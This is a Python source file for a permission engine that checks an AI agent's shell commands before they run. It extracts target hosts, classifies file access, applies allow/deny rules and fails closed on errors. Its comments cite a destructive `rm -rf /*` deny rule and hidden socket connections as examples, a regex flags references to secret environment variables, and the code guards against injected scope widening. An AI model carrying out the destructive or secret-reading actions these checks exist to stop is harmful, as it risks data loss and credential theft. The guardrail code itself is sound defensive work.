				script, script_args = inner[j + 1], inner[j + 2:]
				found = extract_command_targets(script)
				for arg in script_args:  # `sh -c 'curl "$0"' host`: the args feed the script
					found += extract_command_targets('curl ' + shlex.quote(arg))
				targets.extend(t for t in found if t not in targets)
				break
	return targets


def _in_spans(span: Tuple[int, int], spans: List[Tuple[int, int]]) -> bool:
	"""True when ``span`` lies entirely inside one of ``spans``."""
	return any(s <= span[0] and span[1] <= e for s, e in spans)


def _token_spans(command: str, tokens: List[str]) -> List[Tuple[int, int]]:
	"""(start, end) spans of every occurrence of each token in ``command``."""
	spans = []
	for tok in set(tokens):
		if not tok:
			continue
		pos = command.find(tok)
		while pos != -1:
			spans.append((pos, pos + len(tok)))
			pos = command.find(tok, pos + 1)
	return spans


def extract_command_targets(command: str) -> List[str]:
	"""Extract target-like values (IPs, hosts, URLs) from a shell command string.

	Uses safecmd's parsed sub-command arguments and checks each individually,
	which naturally excludes heredoc content, quoted code strings, etc.
	Falls back to regex on raw string if parsing fails.

	Args:
		command: Shell command string

	Returns:
		List of detected target strings
	"""
	targets = []
	seen = set()

	# Docker/podman image names and `-p` publish values name local lab resources, not
	# targets: the raw IP/URL sweep below skips them (`docker run -p 127.0.0.1:8080:80 app`).
	container_local = []
	paths = detect_paths(command)
	cmd_names = set(_extract_cmd_names(command))

	found = 0  # targets added, repeats included

	def _add_target(value: str):
		nonlocal found
		found += 1
		if value not in seen:
			seen.add(value)
			targets.append(value)

	def _check_arg(arg: str, is_network_cmd: bool = False, cmd_base: str = ''):
		"""Check a single argument for targets (URLs, IPs, hosts).

		``is_network_cmd`` is True when the owning sub-command actually connects out
		(curl/nmap/...). For those, file/code-looking args are NOT skipped — they must
		still reach the target-scope check so a host like ``example.zip`` isn't run
		un-scoped. The extension/code skips apply only to local/file commands.
		"""
		# Skip flags
		if arg.startswith('-'):
			return
		# UNC / non-HTTP scheme forms (`//host/share`, `\\\\host\\share`, `smb://host`):
		# the target is the authority, never the leading-'/' path pathlib would make of it.
		structural = _structural_target(arg, is_network_cmd, cmd_base)
		if structural:
			_add_target(structural)
			return
		# Check for URLs first (before file path/extension checks — URLs can have .sh etc.)
		url_match = URL_PATTERN.search(arg)
		if url_match:
			# Strip trailing shell/sentence punctuation the pattern may have swallowed
			# (e.g. a config line `proxy_pass http://127.0.0.1:8080;` yields the URL with a
			# trailing ';'). These are never part of a real target and otherwise produce a
			# malformed authority downstream (urlparse(...).port on "8080;" raises). A balanced
			# trailing bracket (a real URL) is kept — see _strip_trailing_delims.
			_add_target(_strip_trailing_delims(url_match.group()))
			return
		# Skip file paths, command names
		if _is_file_path(arg) or arg in cmd_names:
			return
		# Skip file-like extensions and code member-access tokens for NON-network commands.
		# DNS alone can't reject these — many extensions are real TLDs with parked/wildcard
		# DNS (README.md, .sh, .zip) and member-access like Date.now resolves via the .now
		# TLD. Restricted to non-network commands so a real host arg to curl/nmap (e.g.
		# example.zip, Example.com) still reaches the target-scope check below.
		if not is_network_cmd and (arg.lower().endswith(_NON_TARGET_EXTS) or _CODE_MEMBER_RE.match(arg)):
			return
		# Skip args that are part of detected file paths
		if any(arg in p for p in paths):
			return
		# CIDR ranges (e.g. 10.0.0.0/8) are targets by definition — they don't resolve
		# via DNS and classify_target may not flag them, so handle explicitly. Dropping
		# them silently would let `nmap 10.0.0.0/8` scan an un-scoped range unchecked.
		if _CIDR_RE.match(arg):
			_add_target(arg)
			return
		# ssh/scp/rsync-style `user@host` (and `user@host:/path`) — the host is the
		# target; strip the user@ and any remote-path suffix so `ssh root@10.0.0.9` and
		# `scp f admin@10.0.0.9:/tmp/` are scoped on the host instead of dropped whole.
		if '@' in arg and '://' not in arg:
			host_candidate = arg.rsplit('@', 1)[1]
			if host_candidate.startswith('[') and ']' in host_candidate:
				# `user@[v6]:/remote/path` -> `[v6]` (keep a numeric `[v6]:port`)
				end = host_candidate.index(']') + 1
				if not re.fullmatch(r'(?::\d{1,5})?', host_candidate[end:]):
					host_candidate = host_candidate[:end]
			elif host_candidate.count(':') > 1 and _canonical_authority(host_candidate):
				pass  # bare IPv6 literal (`ssh root@2001:db8::1`): its colons are not a port/path
			else:
				head, sep, tail = host_candidate.partition(':')
				if sep and not re.fullmatch(r'\d{1,5}', tail):
					host_candidate = head  # `host:/remote/path` (keep a numeric `host:port`)
			if _is_network_target(host_candidate):
				arg = host_candidate
			elif is_network_cmd and _canonical_authority(host_candidate):
				# `ssh root@localhost`: the '@' marks a host even without a dot.
				_add_target(_canonical_authority(host_candidate))
				return
		# Check if it's a network target (IP, host, host:port)
		if _is_network_target(arg):
			# For hosts (not IPs), verify DNS resolution
			if not _is_ip_literal(arg):
				host_part = arg.rsplit(':', 1)[0] if ':' in arg else arg
				if not _resolves(host_part):
					return
			_add_target(arg)

	# Parse with safecmd and check each argument
	try:
		from safecmd.bashxtract import extract_commands
		parsed_cmds, _, _ = extract_commands(command)
		for args in parsed_cmds:
			if not args:
				continue
			# Docker/podman sub-commands: check the command run inside the container
			if _cmd_basename(args[0]) in _CONTAINER_CLIS:
				container_local.extend(_parse_container_cmd(args)[1])
				for target in _container_targets(args):
					_add_target(target)
				continue
			cmd_base = _cmd_basename(args[0])
			is_network_cmd = cmd_base in _NETWORK_CMDS
			before = found
			for arg in args[1:]:
				_check_arg(arg, is_network_cmd, cmd_base)
			if is_network_cmd:
				literal = found > before
				for prev, arg in zip(args, args[1:]):
					# Best effort: next to a literal host, an arg after a flag is taken as its value
					# (`curl -o $OUT http://h/`), even after a boolean flag (`curl -s $u http://h/`).
					if literal and (prev.startswith('-') or arg.startswith('-')):
						continue
					host = re.sub(r'^\w+://', '', arg).split('/')[0].rsplit('@', 1)[-1]
					if _SHELL_EXPANSION_RE.search(host):
						_add_target(f'{_EXPANSION_MARKER}{arg}>')
					elif _IP_INT_RE.fullmatch(arg) and 1 << 24 <= int(_normalize_ip(arg) or 0) < 1 << 32:
						_add_target(arg)  # IPv4 written as one integer (`curl 3325256705`)
	except Exception:
		# Parse failed: the per-arg walk ran nothing, so fall back to the raw-string
		# host sweep too (the IP/URL sweep below runs unconditionally).
		if not _SHELL_META_RE.search(command):  # a single plain docker/podman command
			try:
				plain_args = shlex.split(command)
			except ValueError:
				plain_args = []
			if plain_args and _cmd_basename(plain_args[0]) in _CONTAINER_CLIS:
				container_local.extend(_parse_container_cmd(plain_args)[1])
		local_spans = _token_spans(command, container_local)
		for match in PII_PATTERNS["host"].finditer(command):
			host = match.group()
			if _in_spans(match.span(), local_spans):
				continue
			if host not in cmd_names and host not in seen and _resolves(host):
				_add_target(host)

	# Fail-closed raw-command sweep for IPs and URLs — ALWAYS, not only on parse
	# failure. The per-argument walk above cannot see a target hidden inside a single
	# multi-token argument: an IP in a `python3 -c "...s.connect(('10.0.0.9',21))..."`
	# code string, or a non-http scheme the arg checker's URL regex ignores
	# (`curl ftp://10.0.0.9/`). A bare IPv4 or an http(s) URL is an UNAMBIGUOUS network
	# target, so sweeping the whole string for them is false-positive-safe and stops
	# scope enforcement from being bypassed by where the target sits in the command —
	# the pre-#949 behaviour this restores. (A bare HOSTNAME buried in a code string
	# stays a documented residual: resolving it here is DNS-rebinding- and FP-prone.)
	# ponytail: IP+URL only; hostname-in-code residual, add a quoted-region host sweep if it bites.
	local_spans = _token_spans(command, container_local)
	for match in URL_PATTERN.finditer(command):
		if not _in_spans(match.span(), local_spans):
			_add_target(_strip_trailing_delims(match.group()))
	for match in PII_PATTERNS["ipv4"].finditer(command):
		ip = match.group()
		if _in_spans(match.span(), local_spans):
			continue
		if not any(ip in t for t in targets) and not any(ip in p for p in paths):
			_add_target(ip)

	# Target-list files (nmap/masscan `-iL`, `--target-file`) hide the real targets in
	# a file we can't read here, so their scope can't be confirmed. Surface a sentinel
	# target with no allow rule so the scope check fails closed (asks) instead of
	# allowing the scan because extraction found nothing.
	if _TARGET_FILE_RE.search(command):
		_add_target("<unverified targets from -iL file>")

	return targets


_SHELL_PARSER_WARNED = False


def _warn_shell_parser_unavailable(reason: str) -> None:
	"""Warn ONCE that the shfmt-based shell parser is unavailable, then let the
	caller fall back to the non-shfmt path (whole-command approval).

	This is deliberately a Warning, not an Error, and it does NOT claim the ai
	addon is missing: ``litellm`` (the ai addon) can be installed while the shell
	parser — ``safecmd`` + the ``shfmt`` binary it shells out to — is not. Without
	it the guardrail can't split a command into sub-commands, so
	``_check_action_type`` falls back to asking the user to approve the whole
	command (safe, just coarser). Warn once so a long agent run isn't spammed on
	every shell command.
	"""
	global _SHELL_PARSER_WARNED
	if _SHELL_PARSER_WARNED:
		return
	_SHELL_PARSER_WARNED = True
	from secator.rich import console
	from secator.output_types import Warning
	console.print(Warning(
		message=f'{reason}: shell commands cannot be sub-parsed for guardrails — '
		'falling back to whole-command approval. Run "secator install addons ai" '
		'to enable precise per-subcommand parsing.'
	))


def _parse_subcommands(command: str) -> List[List[str]]:
	"""Parse a shell command into sub-command token lists via safecmd's parser.

	Uses shfmt (via safecmd) to properly parse pipes, &&, ||, ;, subshells,
	and command substitutions. Returns an empty list if parsing fails (caller
	should prompt the user to approve the whole command).

	Args:
		command: Full shell command string

	Returns:
		List of token lists, one per sub-command, or [] if parsing fails.
	"""
	try:
		from safecmd.bashxtract import extract_commands
	except ImportError:
		# NOT a missing *ai* addon (litellm can be present without the shell parser).
		_warn_shell_parser_unavailable('Missing safecmd shell parser')
		return []
	try:
		# Normalize LLM-generated multiline commands: join lines where a pipe/operator
		# starts the next line (e.g. "cmd1\n| cmd2" -> "cmd1 | cmd2")
		command = re.sub(r'\s*\n\s*(\||\&\&|\|\|)', r' \1', command)
		cmds, _, _ = extract_commands(command)
		return [c for c in cmds if c]
	except FileNotFoundError:
		# safecmd is installed but the `shfmt` binary it shells out to isn't on PATH.
		_warn_shell_parser_unavailable('Missing shfmt binary')
		return []
	except Exception:
		return []


def _extract_cmd_names(command: str) -> List[str]:
	"""Extract command names (first token of each sub-command); [] on parse failure."""
	return [c[0] for c in _parse_subcommands(command)]


def _is_wrapper_operand(token: str) -> bool:
	"""Heuristic: is this token a wrapper operand (numeric duration / KEY=VALUE), not the inner cmd?"""
	if re.fullmatch(r'\d+(?:\.\d+)?[smhd]?', token):
		return True
	if re.fullmatch(r'[A-Za-z_][A-Za-z0-9_]*=.*', token):
		return True
	return False


def _peel_wrapper(args: List[str]) -> List[str]:
	"""Strip leading exec-wrapper binaries to reach the inner command's tokens.

	Bare `env`/`sudo` (no inner command) is returned as-is so it's still checked by name.
	"""
	wrappers = _exec_wrappers()
	tokens = args
	for _ in range(len(args)):  # bounded peels (guards against pathological nesting)
		if not tokens:
			return tokens
		name = tokens[0].rsplit('/', 1)[-1]
		if name not in wrappers:
			return tokens
		rest = tokens[1:]
		# Peel proxychains/firejail/flock/runuser/... past their OWN args (value-opts,
		# positional lockfile/config, `-c '<cmd>'`) so the leaf payload is what gets classified.
		opts_with_val, n_pos, cmd_opts = _WRAPPER_ARG_GRAMMAR.get(name, (_EMPTY, 0, _EMPTY))
		i = 0
		pos_seen = 0
		while i < len(rest):
			tok = rest[i]
			if tok == '--':  # end-of-options: the inner command starts next
				i += 1
				break
			if tok in cmd_opts and i + 1 < len(rest):  # `-c '<cmd>'` — re-parse & peel the nested payload
				nested = _split_cmd_string(rest[i + 1])
				return _peel_wrapper(nested) if nested else tokens
			if tok in opts_with_val and i + 1 < len(rest):  # option that consumes its value
				i += 2
				continue
			if tok.startswith('-') or _is_wrapper_operand(tok):
				i += 1
				continue
			if pos_seen < n_pos:  # wrapper's own positional (flock lockfile / su user)
				pos_seen += 1
				i += 1
				continue
			break
		if i >= len(rest):
			return tokens  # wrapper with no inner command — check it by name
		tokens = rest[i:]
	return tokens


def _match_command_glob(command: str, pattern: str) -> bool:
	"""Anchored glob match where '*' does NOT cross '/' (so `rm -rf /*` spares `rm -rf /tmp/x`)."""
	regex = ''.join('[^/]*' if ch == '*' else re.escape(ch) for ch in pattern)
	return re.fullmatch(regex, command) is not None


def _resolve_path(path: str, cwd: str = "") -> str:
	"""Resolve a path to absolute for consistent rule matching.

	Args:
		path: The path to resolve
		cwd: Effective working directory (from cd commands in the shell chain).
			 If empty, uses the real CWD.
	"""
	from pathlib import Path
	try:
		p = Path(path).expanduser()
		if not p.is_absolute() and cwd:
			p = Path(cwd) / p
		return str(p.resolve())
	except (OSError, ValueError):
		return path


def detect_paths_with_access(command: str) -> List[Tuple[str, str]]:
	"""Extract file paths with access type from a shell command string.

	Uses safecmd's bash parser (shfmt) for proper argument splitting.
	Redirects (>, >>, 2>) are always classified as 'write'.
	Other paths are classified based on the sub-command's classification.

	Args:
		command: Shell command string

	Returns:
		List of (resolved_path, access_type) tuples where access_type is 'read' or 'write'
	"""
	seen = set()
	paths = []
	effective_cwd = ""  # tracks cd commands in the shell chain

	def _add_path(path: str, access: str):
		resolved = _resolve_path(path, cwd=effective_cwd)
		if resolved not in seen:
			seen.add(resolved)
			paths.append((resolved, access))

	def _extract_docker_volumes(args: List[str]):
		"""Extract host paths from docker/podman volume mounts."""
		for j, p in enumerate(args):
			if p in ('-v', '--volume') and j + 1 < len(args):
				host_path = args[j + 1].split(':')[0]
				if _is_file_path(host_path):
					_add_path(host_path, "read")
			elif p.startswith('--mount'):
				mount_val = p.split('=', 1)[1] if '=' in p else (args[j + 1] if j + 1 < len(args) else '')
				for fld in mount_val.split(','):
					if fld.startswith(('source=', 'src=')):
						host_path = fld.split('=', 1)[1]
						if _is_file_path(host_path):
							_add_path(host_path, "read")

	# Use safecmd for proper bash parsing (handles quotes, pipes, &&, etc.)
	try:
		from safecmd.bashxtract import extract_commands
		parsed_cmds, _, redirects = extract_commands(command)
	except Exception:
		return paths

	# Redirects are always writes (no _is_file_path check — redirect targets are always paths)
	for _, dest in redirects:
		if dest and not dest.startswith('&'):
			_add_path(dest, "write")

	for args in parsed_cmds:
		if not args:
			continue
		cmd_name = args[0]

		# Track cd commands to resolve relative paths in subsequent sub-commands
		if cmd_name == 'cd' and len(args) > 1:
			cd_target = args[1]
			from pathlib import Path
			try:
				p = Path(cd_target).expanduser()
				if p.is_absolute():
					effective_cwd = str(p.resolve())
				elif effective_cwd:
					effective_cwd = str((Path(effective_cwd) / p).resolve())
				else:
					effective_cwd = str(p.resolve())
			except (OSError, ValueError):
				pass
			continue

		# Docker/podman: only check volume mounts, container paths are sandboxed
		if cmd_name in ('docker', 'podman'):
			_extract_docker_volumes(args)
			continue

		# Interpreter -c: everything after -c is code, not file paths
		if cmd_name in ('python', 'python3', 'bash', 'sh', 'zsh', 'ruby', 'perl', 'node') and '-c' in args:
			continue

		# Classify command to determine default access type
		cmd_class = classify_command(cmd_name)
		base_access = "write" if cmd_class == "write" else "read"

		# Output-flag destinations are writes (curl -o/wget -O), not reads.
		cmd_base = cmd_name.rsplit('/', 1)[-1]
		write_flags = OUTPUT_FLAG_COMMANDS.get(cmd_base, frozenset())
		reads_input_files = cmd_base in INPUT_FILE_COMMANDS

		sub_args = args[1:]
		i = 0
		while i < len(sub_args):
			arg = sub_args[i]
			# curl/wget file-body reads: `@file`, `-d@file`, `field=@file`, and wget's
			# `--post-file[=]file`. Take the path after the last '@' (skip URLs, whose
			# own `user@host` also contains '@'), validated as a real path.
			if reads_input_files:
				cand = None
				if '@' in arg and '://' not in arg:
					cand = arg.rsplit('@', 1)[1]
				elif arg.split('=', 1)[0] == '--post-file':
					cand = arg.split('=', 1)[1] if '=' in arg else (sub_args[i + 1] if i + 1 < len(sub_args) else None)
					if '=' not in arg and cand is not None:
						i += 1
				if cand and cand != '-' and _is_file_path(cand):
					_add_path(cand, "read")
					i += 1
					continue
			if write_flags:
				dest = None
				if arg in write_flags and i + 1 < len(sub_args):  # -o FILE / --output FILE
					dest, i = sub_args[i + 1], i + 1
				elif '=' in arg and arg.split('=', 1)[0] in write_flags:  # --output=FILE
					dest = arg.split('=', 1)[1]
				else:  # -oFILE (short attached form)
					for f in write_flags:
						if len(f) == 2 and arg.startswith(f) and len(arg) > 2:
							dest = arg[2:]
							break
				if dest and dest != '-':  # '-' is stdout, not a file
					_add_path(dest, "write")
					i += 1
					continue
			if not arg.startswith('-') and _is_file_path(arg) and not _is_path_free_target(arg, cmd_base):
				_add_path(arg, base_access)
			i += 1

	return paths


def detect_paths(command: str) -> List[str]:
	"""Extract file paths from a shell command string.

	Handles compound commands (&&, ||, ;, |) by splitting first.

	Args:
		command: Shell command string

	Returns:
		List of detected file paths
	"""
	return [path for path, _ in detect_paths_with_access(command)]


SENSITIVE_ENV_PATTERNS = re.compile(
	r'\$\{?([A-Z_]*(?:KEY|SECRET|TOKEN|PASSWORD|PASSWD|CREDENTIAL|AUTH)[A-Z_]*)\}?',
	re.IGNORECASE
)


def detect_sensitive_env_vars(command: str) -> List[str]:
	"""Detect references to sensitive environment variables in a command.

	Matches $VAR and ${VAR} patterns where the variable name contains
	KEY, SECRET, TOKEN, PASSWORD, PASSWD, CREDENTIAL, or AUTH.

	Returns:
		List of matched variable names (e.g. ['ANTHROPIC_API_KEY'])
	"""
	return list(set(SENSITIVE_ENV_PATTERNS.findall(command)))


def classify_command(cmd_name: str) -> str:
	"""Classify a command as read, write, execute, or other.

	Args:
		cmd_name: The command name (first token)

	Returns:
		One of: 'read', 'write', 'execute', 'other'
	"""
	base = cmd_name.rsplit('/', 1)[-1]
	if base in READ_COMMANDS:
		return "read"
	if base in WRITE_COMMANDS:
		return "write"
	if base in EXECUTE_COMMANDS:
		return "execute"
	return "other"


def build_target_choices(target: str) -> List[Dict]:
	"""Build multi-select choices for an unknown target.

	Args:
		target: The target string (IP, host, domain, or URL)

	Returns:
		List of choice dicts with label, rules, selected keys
	"""
	from urllib.parse import urlparse

	# Build rules from the canonical form the check will look up (see normalize_target).
	target = normalize_target(target)
	# Detect if target is a URL and extract components
	is_url = target.startswith(('http://', 'https://'))
	if is_url:
		parsed = urlparse(target)
		host = parsed.hostname or target
		malformed_port = False
		try:
			port = parsed.port
		except ValueError:  # malformed port (`http://h:8o/`): offer host-level choices only
			port = None
			malformed_port = True
		base_path = f"{parsed.scheme}://{parsed.netloc}{parsed.path}" if parsed.path else f"{parsed.scheme}://{parsed.netloc}"
		host_port = f"{host}:{port}" if port else host

		host_rules = [
			f"target({host})", f"target({host}:*)",
			f"target((http|https)://{host}:*/*)", f"target((http|https)://{host}/*)",
		]
		choices = [
			{
				"label": f"Allow this URL only ({base_path})",
				"rules": [f"target({base_path}*)"],
			},
			{
				"label": f"Allow all URLs from {host_port}",
				"rules": host_rules,
			},
			{
				"label": f"Allow all URLs from {host} (any port)",
				"rules": host_rules,
			},
			{
				"label": "All of the above",
				"rules": host_rules,
			},
			{
				"label": "Deny (block this action)",
				"rules": [],
			},
		]
		if malformed_port:
			# A URL-only rule would be built from the malformed authority and never match
			# what the check scopes (the host): offer the host-level allow + deny only.
			choices = [choices[2], choices[4]]
		# Deduplicate options 2 and 3 when there's no port
		elif not port:
			choices = [choices[0], choices[1], choices[3], choices[4]]
	else:
		host_rule = f"target({target})"
		port_rule = f"target({target}:*)"
		url_rule = f"target((http|https)://{target}:*/*)"

		choices = [
			{
				"label": f"Allow {target} only",
				"rules": [host_rule],
			},
			{
				"label": f"Allow {target} (any port)",
				"rules": [host_rule, port_rule],
			},
			{
				"label": f"Allow all URLs from {target} (any port)",
				"rules": [host_rule, port_rule, url_rule, f"target((http|https)://{target}/*)"],
			},
			{
				"label": "All of the above",
				"rules": [host_rule, port_rule, url_rule, f"target((http|https)://{target}/*)"],
			},
			{
				"label": "Deny (block this action)",
				"rules": [],
			},
		]
	return choices


@dataclass
class PermissionResult:
	"""Result of a permission check."""
	decision: str  # 'allow', 'deny', 'ask'
	reason: str = ""
	targets: List[str] = field(default_factory=list)
	paths: List[str] = field(default_factory=list)
	shell_command: str = ""  # full command when prompting for shell approval


def _is_default_deny(result: "PermissionResult") -> bool:
	"""True if `result` is the catch-all "no rule matched" deny, not an explicit deny rule."""
	return "No rule for" in result.reason


# Scope-adjacent finding types: a `target` finding feeds the workspace's targets/scope,
# so an injected add_finding of one could widen what later runs treat as in-scope. Minting
# one requires human approval (see _check_action) rather than the blanket add_finding allow.
_PRIVILEGED_FINDING_TYPES = frozenset({"target"})


def _is_privileged_finding_type(action: Dict) -> bool:
	"""True if an add_finding action would mint a downstream-trusted (scope-widening) finding."""
	return str(action.get("_type", "")).strip().lower() in _PRIVILEGED_FINDING_TYPES


class PermissionEngine:
	"""Evaluate AI actions against allow/deny/ask permission rules.

	Evaluation order: deny > allow > ask > default deny.
	Two-step validation: (1) action type check, (2) target/path check.
	"""

	def __init__(
		self, config: Dict, targets: List[str] = None, workspace: str = "",
		in_scope=None, out_of_scope=None, isolated: bool = False
	):
		self.targets = targets or []
		self.workspace = str(workspace)
		# --isolated: every run_shell executes inside a per-runner sandbox container, so
		# the container (not the host rules) is the command/filesystem boundary. The engine
		# bakes this into its verdict — shell-command + path asks resolve to `allow`, while
		# target (network egress) and sensitive-env decisions are unaffected. See check_action.
		self.isolated = bool(isolated)
		# Mandate-derived allow/deny target lists (run-opts injected by the API from the
		# run's covering mandates). Empty = no mandate boundary (CLI): fall through to the
		# config/runtime rules + interactive ask. Same host_in_scope every runner uses —
		# CIDR containment + anchored regex, not the old parallel _compile_patterns.
		self.in_scope = as_scope_list(in_scope)
		self.out_of_scope = as_scope_list(out_of_scope)
		self.rules = {"allow": [], "deny": [], "ask": []}
		self.runtime_allow: List[Tuple[str, List[str]]] = []
		# The rule strings granted to this engine (add_runtime_allow), kept as the live list a
		# subagent engine reads through `inherit_runtime_allow`. Grants added here later reach
		# children already running in this process.
		self._granted_rules: List[str] = []
		# The parent engine's live granted-rule list (strings), read on every check and never
		# written: a parent's grants reach the child, nothing the child grants reaches the parent.
		self.inherited_allow: List[str] = []
		# Exact shell command strings the user approved this run (allow / allow_all).
		# The re-check after an approval consults this so a compound command isn't
		# re-parsed and re-prompted per round (it prompts once, then resolves).
		self.approved_shell_commands: set = set()

		for category in ("allow", "deny", "ask"):
			for rule_str in config.get(category, []):
				resolved = self._resolve_variables(rule_str)
				rule_type, patterns = parse_rule(resolved)
				self.rules[category].append((rule_type, patterns))

	def _resolve_variables(self, rule: str) -> str:
		"""Replace {workspace} and {targets} variables in a rule string."""
		result = rule.replace("{workspace}", self.workspace)
		if "{targets}" in result:
			targets_str = ",".join(self.targets)
			result = result.replace("{targets}", targets_str)
		# Expand ~ to actual home directory in path patterns
		if "~/" in result:
			from pathlib import Path
			result = result.replace("~/", str(Path.home()) + "/")
		return result

	def check_action(self, action: Dict) -> PermissionResult:
		"""THE single decision point: return the FINAL verdict for an action.

		Precedence deny > allow > ask > default-deny, evaluated over ordered layers
		(action-type/shell, targets, paths, sensitive-env). Two cross-cutting rules are
		baked in here so the caller acts on the verdict with no post-processing:

		* Isolation (``self.isolated``): the sandbox container is the command/filesystem
		  boundary, so the shell-command and path layers are dropped to ``allow``. Target
		  (network egress) and sensitive-env layers are UNAFFECTED — those still gate.
		* Fail-safe: a fault in the sub-steps (rule/regex matching, path/env detection —
		  all over LLM-shaped input) resolves deterministically to a non-``ask`` verdict,
		  never an ``ask`` (which would spin the caller's prompt loop) and never a
		  propagated crash. The authz-critical layers fail CLOSED regardless of isolation:
		  a target/scope-resolution or sensitive-env fault is a ``deny`` (handled inside
		  ``_decide``), so isolation's ``allow`` fallback (below) covers ONLY shell-command
		  and path faults — the layers the sandbox legitimately bounds.
		"""
		action_type = action.get("action", "")
		try:
			return self._decide(action_type, action)
		except (ValueError, TypeError, re.error) as e:
			# Enumerated faults the layers below can raise on malformed/unresolvable
			# input: ipaddress/urlparse scope resolution -> ValueError; rule + scope
			# matching -> re.error; path/env detection -> ValueError/TypeError. A
			# guardrail fault must fail-safe, not ask/crash (see docstring).
			if self.isolated and action_type == "shell":
				return PermissionResult(decision="allow", reason="isolated: checker error, sandbox is the boundary")
			return PermissionResult(decision="deny", reason=f"guardrail check error (fail-closed): {type(e).__name__}")

	def _decide(self, action_type: str, action: Dict) -> PermissionResult:
		"""Ordered layer evaluation for :meth:`check_action` (see it for the contract)."""
		# Layer 1: the action itself (shell sub-commands, task/workflow names).
		result = self._check_action_type(action_type, action)
		if result.decision == "deny":
			return result
		# Isolation drops the shell-command layer: an unknown-command / parse-failure
		# `ask` on a shell action becomes allow, but we fall through to still enforce
		# targets + sensitive-env below (network/secret access is NOT the sandbox's job).
		isolated_shell = self.isolated and action_type == "shell"
		if result.decision == "ask" and not isolated_shell:
			return result

		# Layer 2: targets (network egress) — UNAFFECTED by isolation. Always enforce when
		# targets exist — a missing catch-all falls to ask (via _check_values), never allow.
		targets_to_check = self._extract_targets(action)
		if targets_to_check:
			# Network-egress authz must fail CLOSED even under isolation: isolation drops
			# only the shell-command/path layers, NOT targets. A scope/target-resolution
			# fault here is a deny (never the outer isolated-shell allow), so an exception
			# on one target can't skip authz for the rest. (CodeRabbit CWE-863.)
			try:
				target_result = self._check_values(
					"target", targets_to_check, isolated_shell=isolated_shell)
			except (ValueError, TypeError, re.error) as e:
				return PermissionResult(
					decision="deny", reason=f"target check error (fail-closed): {type(e).__name__}")
			if target_result.decision == "deny":
				return target_result
			if target_result.decision == "ask":
				return PermissionResult(
					decision="ask",
					reason=target_result.reason,
					targets=target_result.targets
				)

		# Layer 3: paths (shell only). Explicit path-deny rules ALWAYS block (even isolated);
		# only "no rule" path asks are dropped to allow under isolation (the sandbox is the
		# filesystem boundary).
		if action_type == "shell":
			command = action.get("command", "")
			paths_with_access = detect_paths_with_access(command)
			if paths_with_access:
				ask_paths = []
				for path, access in paths_with_access:
					path_result = self._check_value(access, path)
					if path_result.decision == "deny":
						if _is_default_deny(path_result):
							ask_paths.append((path, access))  # unknown path -> ask (or dropped if isolated)
						else:
							return PermissionResult(  # explicit deny rule: block even in isolation
								decision="deny",
								reason=path_result.reason,
								paths=[path]
							)
					if path_result.decision == "ask":
						ask_paths.append((path, access))
				if ask_paths and not isolated_shell:
					return PermissionResult(
						decision="ask",
						reason=f"Unknown {ask_paths[0][1]}(s): {ask_paths[0][0]}",
						paths=[p for p, _ in ask_paths]
					)

		# Layer 4: sensitive env variable references (shell only) — UNAFFECTED by isolation.
		if action_type == "shell":
			command = action.get("command", "")
			# Secret-reference detection also fails CLOSED even under isolation (waiving it
			# is not the sandbox's job): a detector fault is a deny, not an isolated allow.
			try:
				sensitive_vars = detect_sensitive_env_vars(command)
			except (ValueError, TypeError, re.error) as e:
				return PermissionResult(
					decision="deny", reason=f"sensitive-env check error (fail-closed): {type(e).__name__}")
			if sensitive_vars:
				return PermissionResult(
					decision="ask",
					reason=f"References sensitive env var(s): {', '.join(sensitive_vars)}",
					targets=sensitive_vars,
				)

		# No blocking layer fired: allow when layer 1 allowed (or was an isolated-shell
		# drop); otherwise default-deny.
		if result.decision == "allow":
			return result
		if isolated_shell:
			return PermissionResult(decision="allow", reason="isolated: shell/path allowed (sandbox is the boundary)")
		return PermissionResult(decision="deny", reason=f"No matching rule for {action_type}")

	def _has_rules_for(self, rule_type: str) -> bool:
		"""Check if any rules exist for the given rule type."""
		# in_scope/out_of_scope force the target-check step so out-of-scope targets are caught.
		if rule_type == "target" and (self.in_scope or self.out_of_scope):
			return True
		for category in ("allow", "deny", "ask"):
			for rt, _ in self.rules[category]:
				if rt == rule_type:
					return True
		return any(rt == rule_type for rt, _ in self._runtime_rules())

	def _runtime_rules(self) -> List[Tuple[str, List[str]]]:
		"""This engine's runtime allow rules followed by the ones inherited from its parent."""
		return self.runtime_allow + [parse_rule(r) for r in list(self.inherited_allow)]

	def _check_action_type(self, action_type: str, action: Dict) -> PermissionResult:
		"""Check if the action type is allowed/denied/ask.

		For shell commands, uses safecmd's bash parser (shfmt) to extract
		sub-commands from pipes, &&, ||, ;, and subshells. When parsing fails
		(e.g. unbalanced quotes from LLM), prompts the user for the whole command.
		Returns the most restrictive result (deny > ask > allow).
		"""
		if action_type == "shell":
			command = action.get("command", "")
			if not command.strip():
				return PermissionResult(decision="deny", reason="Empty command")
			# Whole-command-approved short-circuit — checked BEFORE parsing. A command
			# approved this run (an isolated-mode drop, or a prior interactive allow/
			# allow_all) must resolve to allow even when the shell parser can't parse it
			# (compound `for..do..done`, unbalanced quotes, long `&&` chains). The
			# parse-failure `ask` below returns early, so if this check lived only after
			# it, the re-check never cleared and the guardrail loop spun `max_rounds`
			# and then denied with NO prompt (the isolated spin-deny).
			if command.strip() in self.approved_shell_commands:
				return PermissionResult(decision="allow", reason="shell command approved this run")
			subcommands = _parse_subcommands(command)
			if not subcommands:
				# Parse failure — prompt user for the whole command
				return PermissionResult(
					decision="ask",
					reason="Could not parse command",
					shell_command=command,
				)
			most_restrictive = None
			unmatched = []
			for args in subcommands:
				# peel exec-wrappers so the INNER command is checked, not the wrapper name
				inner = _peel_wrapper(args)
				if not inner:
					continue
				cmd_name = inner[0]
				# multi-word denies (e.g. "rm -rf /*") match the full peeled command; names via _check_value
				denied = self._match_shell_command_deny(inner)
				if denied:
					return PermissionResult(decision="deny", reason=f"Denied by rule: shell({denied})")
				result = self._check_value("shell", cmd_name)
				if result.decision == "deny":
					# Distinguish explicit deny rules from "no matching rule" default
					if _is_default_deny(result):
						unmatched.append(cmd_name)
					else:
						return result  # Explicit deny rule hit
					continue
				if result.decision == "ask":
					most_restrictive = result
				elif most_restrictive is None:
					most_restrictive = result
			# (whole-command-approved short-circuit handled at the top of this branch,
			# before parsing, so a parse-failure re-check clears too — see above.)
			if unmatched:
				# dedup while preserving order: a command repeated across subcommands (e.g. a
				# `for`-loop body) must list its name once, not N times.
				unmatched = list(dict.fromkeys(unmatched))
				return PermissionResult(
					decision="ask",
					reason=f"No rule for command(s): {', '.join(unmatched)}",
					shell_command=command,
				)
